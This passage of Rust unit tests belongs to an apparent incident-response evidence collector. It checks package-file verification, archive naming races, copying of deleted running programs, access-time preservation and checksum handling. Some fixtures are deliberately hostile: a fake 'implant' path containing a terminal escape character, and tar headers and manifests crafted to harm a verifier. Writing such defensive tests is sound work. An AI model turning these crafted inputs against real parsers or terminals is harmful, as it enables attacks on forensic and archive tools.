            ("rpm -q --qf [%{FILENAMES}\t%{FILEDIGESTS}\n] -- coreutils libc6 odd", 0, &format!("/usr/bin/ls\t{sha}\n/usr/bin/nl\t{sha}\n/usr/bin/ld\t{wrong}\n/usr/bin/ld\t{sha}\n/usr/bin/odd\t\n/opt/nl\t{small}\n")),
            ("gzip -dc -- /var/lib/pacman/local/coreutils-9.5-1/mtree", 0, &list(&[("ls", sha), ("nl", sha)])),
            ("gzip -dc -- /var/lib/pacman/local/libc6-9.5-1/mtree", 0, &list(&[("ld", sha)])),
            ("gzip -dc -- /var/lib/pacman/local/odd-9.5-1/mtree", 0, "#mtree\n"),
        ];
        for family in [Family::Debian, Family::Rhel, Family::Arch] {
            let w = whose(&Ctx::fake(t.0.clone(), family, &cmds), &asked);
            let said: Vec<&Result<String, String>> = asked.iter().map(|a| &w[&a.0]).collect();
            let own = |r: &Result<String, String>, s: &str| r.as_ref().is_ok_and(|o| o.starts_with("a file of the package ") && o.contains(s));
            assert!(own(said[0], "coreutils, as it was installed") && own(said[2], "libc6, as it was installed") && own(said[3], "odd; there is nothing on record"), "{family:?}: {said:?}");
            assert_eq!((said[1], said[4]), (&Err("its content isn't what the package coreutils installed".into()), &Err("no package installed it".into())), "{family:?}");
        }
    }

    /// Where others can write to the directory, one of them can take the archive's name while it is made:
    /// it gets another one, and nothing that was collected is lost for a name.
    #[test]
    fn a_name_that_is_taken_costs_nothing() {
        let t = Tree::new("taken");
        t.put("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\n");
        let taken = std::cell::RefCell::new(String::new());
        let ctx = Ctx::fake(t.0.clone(), Family::Debian, &[]);
        let d = collect(&ctx, &Order { dir: "/out".into(), ..Order::default() }, &|s| if s == "working out the archive's checksum" {
            let part = t.0.list("/out").remove(0);
            *taken.borrow_mut() = part.trim_end_matches(".part").to_string();
            t.put(format!("/out/{}", taken.borrow()), "");
        }).unwrap();
        let taken = taken.into_inner();
        assert_eq!(d.archive, format!("/out/{}-2.tar.gz", taken.trim_end_matches(".tar.gz")));
        let c = verify(&t.0.p(&d.archive).to_string_lossy()).unwrap();
        assert!(c.whole() && c.beside == Some(true) && std::fs::metadata(t.0.p(&format!("/out/{taken}"))).unwrap().len() == 0, "{c:?}");
        // every one of them: it stays what it is
        t.put("/out/x.tar.part", "all");
        t.put("/out/x.tar", "");
        (2..100).for_each(|n| t.put(format!("/out/x-{n}.tar"), ""));
        assert!(settle(&File::open(t.0.p("/out")).unwrap(), "x", ".tar").is_err() && t.0.read("/out/x.tar.part").unwrap() == b"all");
    }

    /// Every program that would be gone, once, however many processes run it and other accounts started; each
    /// with what became of it.
    #[test]
    fn running_programs_are_copied_whole_or_said_not_to_be() {
        let t = Tree::new("programs");
        let mut programs = Vec::new();
        let mut add = |uid, exe: &str, size: u64, gone, pids: &[i32]| {
            t.sparse(&format!("/exe/{}", programs.len()), size);
            let m = std::fs::metadata(t.0.p(&format!("/exe/{}", programs.len()))).unwrap();
            programs.push(Program { pids: pids.to_vec(), uid, exe: exe.into(), id: (m.dev(), m.ino()), size, gone, ..Program::default() });
        };
        for i in 0..60 {
            add(1000, &format!("/tmp/sleep{i}"), 100, false, &[100 + i]);
        }
        add(33, "/usr/lib/.x/im\u{1b}plant", 200_000, true, &[7, 8]);
        add(0, "/memfd:x", 300, true, &[9]);
        add(0, "/usr/sbin/sshd", 400, false, &[10]);
        add(0, "/opt/huge", FILE_MAX + 1, true, &[11]);
        add(0, "/tmp/ended", 100, true, &[12]);
        let ids: Vec<(u64, u64)> = programs.iter().map(|p| p.id).collect();
        let last = programs.len() - 1;
        // the process with the PID 7 is another one by now
        let open = |pid: i32| {
            let n = match pid { 100.. => pid as usize - 100, 7 => 0, 8 => 60, 9 => 61, 10 => 62, 11 => 63, _ => return Err(io::Error::from(io::ErrorKind::NotFound)) };
            let f = File::open(t.0.p(&format!("/exe/{n}")))?;
            assert_eq!(f.metadata().map(|m| (m.dev(), m.ino()))?, ids[n]);
            Ok(f)
        };
        let mut a = t.archive();
        save_programs(&mut a, &mut programs, &mut HashMap::new(), &|p| p.fleeting().map(String::from), &open).unwrap();
        let missed = a.missed.clone();
        let top = t.end(a);
        let saved = t.0.list(&format!("/{}", top.join("volatile/programs").strip_prefix(&t.0.0).unwrap().display()));
        assert_eq!(saved.len(), 62, "{saved:?}");
        assert!(saved.contains(&"8-im_plant".to_string()) && saved.contains(&"9-memfd_x".to_string()), "{saved:?}");
        assert!(programs[60].fate == "copied whole as volatile/programs/8-im_plant: its file was deleted" && programs[60].sum == hash::hex(&sha2::Sha256::digest(vec![0; 200_000])), "{}", programs[60].fate);
        assert!(programs[62].fate.is_empty() && programs[63].fate.contains("more than is copied") && programs[last].fate.contains("none of its processes"));
        assert!(missed.iter().any(|(w, _)| w.contains("/opt/huge")) && missed.iter().any(|(w, _)| w == "/tmp/ended"), "{missed:?}");
    }

    /// Given up on, a collection stops soon, also while something runs that never asks, and leaves nothing.
    #[test]
    fn a_collection_given_up_on_leaves_nothing() {
        let t = Tree::new("cancel");
        t.put("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\n");
        std::thread::scope(|s| {
            for when in ["network and processes", "logs", "working out the archive's checksum"] {
                let t = &t;
                s.spawn(move || {
                    let ctx = Ctx::fake(t.0.clone(), Family::Debian, &[]);
                    // (a job nobody waits for)
                    let e = collect(&ctx, &Order { dir: "/out".into(), files: true, ..Order::default() }, &|s| if s == when { crate::progress::enter(u64::MAX) }).unwrap_err();
                    assert_eq!(e, "cancelled: nothing was kept", "{when}");
                    let began = std::time::Instant::now();
                    assert!(aside(|| std::thread::sleep(std::time::Duration::from_secs(60))).is_err() && began.elapsed().as_secs() < 30);
                })
                .join()
                .unwrap();
                assert!(t.0.list("/out").is_empty(), "{when}: {:?}", t.0.list("/out"));
            }
        });
        assert_eq!(aside(|| 7).unwrap(), Some(7));
    }

    /// The access times are what they were, in the machine and in the body file.
    #[test]
    fn access_times_are_kept_and_recorded() {
        let t = Tree::new("atime");
        let old = 1_700_000_000;
        for p in ["/root/.bash_history", "/tmp/implant", "/var/log/auth.log", "/etc/passwd"] {
            t.put(p, "root:x:0:0:root:/root:/bin/bash\n");
            File::open(t.0.p(p)).unwrap().set_times(std::fs::FileTimes::new().set_accessed(std::time::UNIX_EPOCH + std::time::Duration::from_secs(old))).unwrap();
        }
        let (_, top) = t.collect("/out", false);
        let body = std::fs::read_to_string(top.join("findings/bodyfile.txt")).unwrap();
        for p in ["/root/.bash_history", "/tmp/implant", "/var/log/auth.log", "/etc/passwd"] {
            assert_eq!(std::fs::metadata(t.0.p(p)).unwrap().atime(), old as i64, "{p}");
            let line = body.lines().find(|l| l.split('|').nth(1) == Some(p));
            assert!(p.starts_with("/var/log") || line.is_some_and(|l| l.split('|').nth(7) == Some("1700000000")), "{p}: {line:?}");
        }
    }

    /// Once the archive is there, it and its checksum are told, whatever happens to the file beside it; and an
    /// empty one says nothing about the archive.
    #[test]
    fn a_checksum_file_that_fails_hides_nothing() {
        let t = Tree::new("beside");
        t.put("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\n");
        let first = t.collect("/out", false).0.archive;
        std::fs::remove_file(t.0.p(&first)).unwrap();
        let host = first.trim_start_matches("/out/").rsplit_once('-').unwrap().0;
        let now = now_epoch();
        for s in now..now + 120 {
            t.put(format!("/out/{host}-{}.tar.gz.sha256", crate::util::compact_utc(s)), "");
        }
        let ctx = Ctx::fake(t.0.clone(), Family::Debian, &[]);
        let d = collect(&ctx, &Order { dir: "/out".into(), ..Order::default() }, &|_| {}).unwrap();
        assert!(d.sha256.len() == 64 && d.missed.iter().any(|(w, y)| w.ends_with(".sha256") && y.contains("note the checksum")), "{:?}", d.missed);
        let c = verify(&t.0.p(&d.archive).to_string_lossy()).unwrap();
        assert!(c.whole() && c.beside.is_none() && c.sha256 == d.sha256, "{c:?}");
    }

    /// What an archive from somewhere else can hold: headers that ask for gigabytes, a manifest with a name
    /// twice or a line that is none.
    #[test]
    fn an_archive_made_to_harm_is_refused() {
        let t = Tree::new("hostile");
        for kind in *b"xL" {
            let mut b = header(b"pax", HEADER_MAX + 1, 0o600, (0, 0), 0, kind);
            b.resize(4 << 20, b'1');
            t.put("/x.tar", &b);
            assert!(verify(&t.0.p("/x.tar").to_string_lossy()).unwrap_err().contains("header is damaged"));
        }
        let mut a = t.archive();
        a.text("case.txt", b"x").unwrap();
        let line = a.manifest.clone();
        a.manifest.extend(line);
        a.manifest.extend(b"no line\x1b\n");
        a.text("manifest.sha256", &a.manifest.clone()).and_then(|()| a.put(&[0; 1024])).and_then(|()| a.shut()).unwrap();
        let c = verify(&t.0.p("/out/evidence-x.tar.gz").to_string_lossy()).unwrap();
        assert!(!c.whole() && c.good == 1 && matches!(&c.bad[..], [(a, twice), (_, line)] if a == "case.txt" && twice.contains("twice") && line.ends_with("no line\\x1b")), "{c:?}");
    }
}
